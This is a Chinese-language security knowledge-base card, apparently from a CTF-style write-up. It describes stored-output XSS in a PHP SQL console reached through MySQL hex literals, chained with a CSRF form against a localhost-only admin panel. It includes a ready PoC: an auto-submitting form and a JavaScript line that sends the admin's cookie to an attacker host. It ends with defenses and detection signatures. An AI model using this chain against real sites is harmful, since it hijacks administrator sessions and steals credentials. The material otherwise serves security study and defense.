---
id: web-generic-xss-sql-console-hex-literal-result-csrf-localhost-admin
title: SQL 在线执行页用 select 0x<hex> 输出未转义脚本构成 XSS：CSRF 自动表单打管理员，后台仅 127.0.0.1 可访问时把 form action 指向 http://127.0.0.1/ 命中本机会话
type: scenario
domain: web
path: web/generic/xss
technique: sql-console-hex-literal-xss-csrf-localhost-admin
tags:
- php
- xss
- csrf
- sql
- hex-literal
- admin
- localhost
- cookie-theft
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:12+08:00'
  notes: 已对照原文全文核对：select 0x3c7363726970743e616c6572742831293c2f7363726970743e 输出未转义脚本、select 0x3078... 输出 0x<script src=http://ip/xss/1.js></script>、CSRF 表单 GET/POST 到 /runsql.php 两版（先外域后 127.0.0.1，与图 04-06 访问日志一致）、btoa(document.cookie) 外带均与原文一致；原文字段/主机已匿名为 admin_xxx.php / <attacker> / ip。原文无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/generic/xss；非 DoS、无『未打通』；卡内无赛事名/题目名/靶场域名/flag 原值。dedup：related 0，top 均为 new（CSRF 类卡机制不同），并列保留。
url: /docs/web/generic/xss/web-generic-xss-sql-console-hex-literal-result-csrf-localhost-admin/
draft: false
kb_aliases:
- SQL 执行结果 XSS
- select 0x 十六进制字面量 XSS
- SQL 控制台 XSS
- CSRF 打管理员 cookie
- 127.0.0.1 限定后台 CSRF
- hex 字面量 绕过 SQL 输入的 XSS
---

## 一句话结论

一个在线执行 SQL 的页面把查询结果原样拼进 HTML，提交 `select 0x3c7363726970743e616c6572742831293c2f7363726970743e`（`<script>alert(1)</script>` 的十六进制字面量）即可让 MySQL 返回的字符串未转义地输出，形成 XSS；再做一个自动提交的 CSRF 表单把带外部脚本的 SQL 发给已登录管理员——当后台/执行页只允许 `127.0.0.1` 访问且管理员从 `http://127.0.0.1/` 操作时，CSRF 表单的 action 要写成 `http://127.0.0.1/...`，让管理员浏览器从本机回环请求，既通过 IP 白名单又带上同源会话，XSS 在管理员上下文执行并用 `btoa(document.cookie)` 外带 Cookie。

## 原理

- **结果未 HTML 编码**：执行页把每行 SQL 结果直接拼进 HTML（未 `htmlspecialchars`）。MySQL 的十六进制字面量 `0x<hex>` 会返回其解码后的字符串：`select 0x3c7363726970743e616c6572742831293c2f7363726970743e` 返回 `<script>alert(1)</script>`，页面渲染即执行。
- **为什么用 hex 字面量**：不用在 SQL 里写引号就能生成任意 `<script>` 文本，绕开输入框/过滤规则对引号尖括号的限制；`select 0x30783c...` 解码后是 `0x<script src=http://ip/xss/1.js></script>`，输出字符串以 `0x` 开头，后面紧跟外部 script 引用即可加载攻击者的 JS。
- **CSRF 打管理员**：XSS 在攻击者自己会话里只是自弹窗；做个托管在攻击者站点的页面，用隐藏表单 + `document.forms[0].submit()`（配合 `history.pushState`）自动 POST 同一条 SQL，并把它投喂/诱导给管理员访问。管理员浏览器带着自己的会话提交，响应页里的 `<script src=...>` 在管理员同源上下文执行。
- **为什么 action 要改成 127.0.0.1**：后台只允许 `127.0.0.1` 访问（直接访问后台页会返回类似 `403: only 127.0.0.1 can find me, so you can get this: http://127.0.0.1/...` 的提示），且管理员是通过 `http://127.0.0.1/` 访问、登录 Cookie 绑在 127.0.0.1 域下。若表单 action 写外部域名，请求来源与 Cookie 域都对不上；改指向 `http://127.0.0.1/runsql.php` 后，请求由管理员浏览器发往本机回环：`REMOTE_ADDR=127.0.0.1` 通过 IP 白名单，并带上管理员在 127.0.0.1 域下的会话 Cookie（原文访问日志里 CSRF 页的 Referer 为 `http://127.0.0.1/admin_xxx.php`，XSS 触发时的 Referer 为 `http://127.0.0.1/runsql.php`）。
- **外带**：外部 JS 里 `self.location = 'http://ip/x.php?v=aaa'+btoa(document.cookie)+'aaa';`，用 `btoa` 把 Cookie base64 后拼进 URL 参数回传，攻击者从访问日志中取出解码。

## 触发条件

- 存在把任意 SQL 查询结果未 HTML 编码输出的在线执行页，且该页/后台对管理员会话开放。
- 有把攻击者页面投喂给管理员（管理员机器人/本机浏览器）的渠道。
- 管理员以 `127.0.0.1` 访问后台时，CSRF 目标要写 `http://127.0.0.1/...`；管理员从其他域访问则用对应同源地址。
- 仅限授权测试。

## 利用步骤

1. 在 SQL 执行页验证：`select 0x3c7363726970743e616c6572742831293c2f7363726970743e` 的结果页弹出 `alert(1)`。
2. 准备外部 JS：`self.location = 'http://<attacker>/x.php?v=aaa'+btoa(document.cookie)+'aaa';`。
3. 构造带外部脚本的 SQL：`select 0x30783c736372697074207372633d687474703a2f2f69702f7873732f312e6a733e3c2f7363726970743e`（hex 解码为 `0x<script src=http://<attacker>/xss/1.js></script>`）。
4. 写 CSRF 页面：`<form action="http://127.0.0.1/runsql.php" method="POST">` + `sql=<上面的 select>`，加自动 submit，投喂给管理员。
5. 管理员浏览器 POST → 响应页执行外部 JS → `x.php?v=aaa<base64 cookie>aaa` 落到攻击者日志；解码得到管理员 Cookie。

## PoC

```html
<html>
  <body>
  <script>history.pushState('', '', '/')</script>
    <form action="http://127.0.0.1/runsql.php" method="POST">
      <input type="hidden" name="sql" value="select 0x30783c736372697074207372633d687474703a2f2f69702f7873732f312e6a733e3c2f7363726970743e" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

```javascript
// http://<attacker>/xss/1.js
self.location = 'http://<attacker>/x.php?v=aaa'+btoa(document.cookie)+'aaa';
```

hex 说明：`30783c736372697074207372633d...` → `0x<script src=http://ip/xss/1.js></script>`；`3c7363726970743e616c6572742831293c2f7363726970743e` → `<script>alert(1)</script>`。

## 变体与关联

- 关联：[[web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce]]（同为管理员本机浏览器上下文绕过 `REMOTE_ADDR` 白名单：那边用 XHR 调 localhost 命令端点，本卡用 CSRF 驱动 SQL 结果 XSS）。
- 变体：hex 字面量被过滤时用 `select unhex('...')`、`select char(...)` 或普通字符串；CSRF 提交可改 `fetch`/`XMLHttpRequest` 或 `<img>`（需 GET 形式）；后台地址也可换 `http://localhost/...`。
- 边界：结果页做了 HTML 编码、只允许固定查询/参数化、管理员不从 127.0.0.1 访问、或 Cookie 带 `SameSite=Lax/Strict`（现代浏览器默认 Lax 后跨站 POST 不再携带 Lax/未声明的 Cookie）时可能失效，需要按 Cookie 属性调整投喂方式（如站内/子域同站）。

## 检测与防御

- 防御：SQL 结果输出一律 HTML 编码；执行页加 CSRF Token 并校验 Origin/Referer；后台不要仅凭 `REMOTE_ADDR` 放行；管理员 Cookie 加 `HttpOnly` + `SameSite`；加 CSP 限制脚本源。
- 检测：SQL 参数以 `select 0x` + 大段 hex 开头；执行页响应含 `<script>`；异常管理员访问外部 js 域名；管理员会话 Cookie 被带出到外域。
